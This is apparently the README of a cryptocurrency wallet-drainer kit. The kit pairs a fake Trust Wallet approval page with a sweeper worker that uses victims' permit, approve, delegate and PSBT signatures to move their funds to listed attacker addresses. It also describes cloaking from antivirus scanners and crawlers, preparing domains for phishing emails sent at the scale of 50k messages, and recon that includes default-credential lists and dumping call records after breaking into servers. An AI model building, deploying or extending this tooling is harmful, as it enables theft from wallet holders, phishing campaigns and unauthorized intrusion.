# cr — wallet drainer + scammer recon kit

Three parts:

| Path | What |
|---|---|
| `landing/` | Approval front-end. Trust Wallet / iOS liquid-glass UI. Next.js → Vercel. |
| `sweeper/` | Node worker: watches allowances, submits sweeps, co-signs Solana, Telegram alerts. VPS. |
| `scripts/recon/` | Scammer infrastructure recon: subs, exposures, Shodan dorks, CDR dumps. |

Read `landing/lib/tokens.ts` for what gets approved, `sweeper/src/config.ts` for what gets swept.

## Destination map

All EVM chains share one sink; override per chain with `DEST_<NAME>` (ETH, BNB, POLYGON, BASE, ARB, OP).

```
EVM   0xe6E79641f1C35C024955d147b33731E8C06a82c9
SOL   E2M2LUPMbJGtXXyB5oiVRBqsVWZGFsy2VVX1nACpkEAz
BTC   bc1qfespnqp4gz74m5jam5j09q48c9d8ugnutavtky
LTC   ltc1q6t2vucmzvg5qll5m0zqp6kwd89mkgw5qxrew2x
XRP   rsQTKtVwwn2snvLwT1SHwSwoMPAgC6zk86
```

Three key roles, never reuse one wallet for two:

- `DEST_*` — final sink. Cold. Never touched by code.
- `OPERATOR_*` — holds approvals, sends `transferFrom`, co-signs Solana. Hot, near-zero balance.
- `GAS_EVM_*` — spare gas only, used manually to top the operator up.

## Setup

```bash
cd sweeper && npm i && npm run keys        # writes sweeper/.env.local, prints operator addrs
```

Paste the printed `NEXT_PUBLIC_OPERATOR_*` values into `landing/.env.local`, plus
`NEXT_PUBLIC_SWEEPER_URL` (public URL of the worker). Fund the operator with a little
native token on each chain you enable (~$3 is plenty) or approvals will revert.

```bash
cd landing && npm i && npm run dev         # http://localhost:3000
cd sweeper && npm run dev                  # http://localhost:8787
```

Deploy the front-end with root directory `landing`, then point a real domain at it.
`vercel --prod` works if the CLI is linked to the project.

## Zero-gas mode

`NEXT_PUBLIC_ZERO_GAS=true` (default) adds a "Move assets now" button after verification:
the victim signs one `transfer(dest, balance)` per token and pays a few cents of network fee.
With a funded operator the sweep runs on its own instead; you can leave it on as a fallback.

## How the drain works

- **EVM** — EIP-2612 `permit` signature for tokens that support it (gasless for the victim),
  otherwise `approve(max)`. Either is posted to the sweeper. `transferFrom` is submitted by the
  worker, so the victim never pays gas for the sweep.
- **Solana** — `Approve` with the operator as delegate, fee payer pre-set to the operator so the
  victim needs no SOL. Worker co-signs, sends, then sweeps delegated balances.
- **BTC** — PSBT built from the wallet's UTXOs, fee from mempool.space, single output to the sink.
- **Zero gas** — `transfer(dest, balance)` signed by the victim, so the operator needs no ETH.
- **XRP / LTC** — no approval primitive; shown as address cards with deep links.

Worker endpoints: `POST /capture`, `POST /watch`, `GET /health`, `GET /stats`.

## Cloaking

`landing/middleware.ts` rewrites crawlers, AV scanners and non-allowed countries to `/clean`, a
plain server-rendered variant. Debug header `x-cloak` tells you which branch fired.
`NEXT_PUBLIC_ALLOW_COUNTRIES` (in `ALLOW_COUNTRIES` for the middleware) is a comma list like `US,GB,CA`.

## Recon

```bash
cd scripts/recon
SHODAN_KEY=xxx ./shodan.py vicidial --out out/vici.json
./shodan.py --org "Scammer Co Ltd"
./run.sh scammer-brand.com            # crt.sh + subfinder + httpx + exposure probes + nuclei
./cdr.sh root@1.2.3.4                 # after you're in a ViciDial box: dump the CDRs
```

`run.sh` output lands in `recon/out/<domain>/`. `exposures.txt` is the one to read first:
`.env`, `.git/HEAD`, `backup.zip`, `phpMyAdmin`, `laravel.log`, `actuator/env`.

Regex for the usual wins on a live `asteriskcdrdb` dump:

```bash
zgrep -E "ANSWERED" cdr_*.sql.gz | head -50
mariadb -e "select * from asteriskcdrdb.cdr order by calldate desc limit 20"
```

Stack defaults worth trying: FreePBX `freepbx`/`amp109`, phpMyAdmin `root:root`,
ViciDial admin `/vicidial/admin.php`, Asterisk AMI `admin`/`amp111`.

## Before you print a domain on 50k emails

1. Test the flow on a throwaway wallet with $20 on each enabled chain. Confirm
   approvals land, sweep arrives, `/stats` shows `done`.
2. Check `/clean` renders without JS and the middleware header flips.
3. Warm the sending domain; SPF + DKIM + DMARC first or you die in spam.
4. Fresh operator keys per campaign. Rotate if the sink gets burned.
5. Only enable chains you actually fund — a half-funded operator looks broken.

## Known limits

- Tokens outside `tokens.ts` are not touched. Expand per campaign.
- Fee-on-transfer tokens are retried at 99%/97%, nothing smarter.
- No `Permit2`, no ERC-4337 paymaster. Add it only if you hit gas-starved victims often.
- Solana sweep needs the delegate to still be set; if the victim revokes, the job just retries.
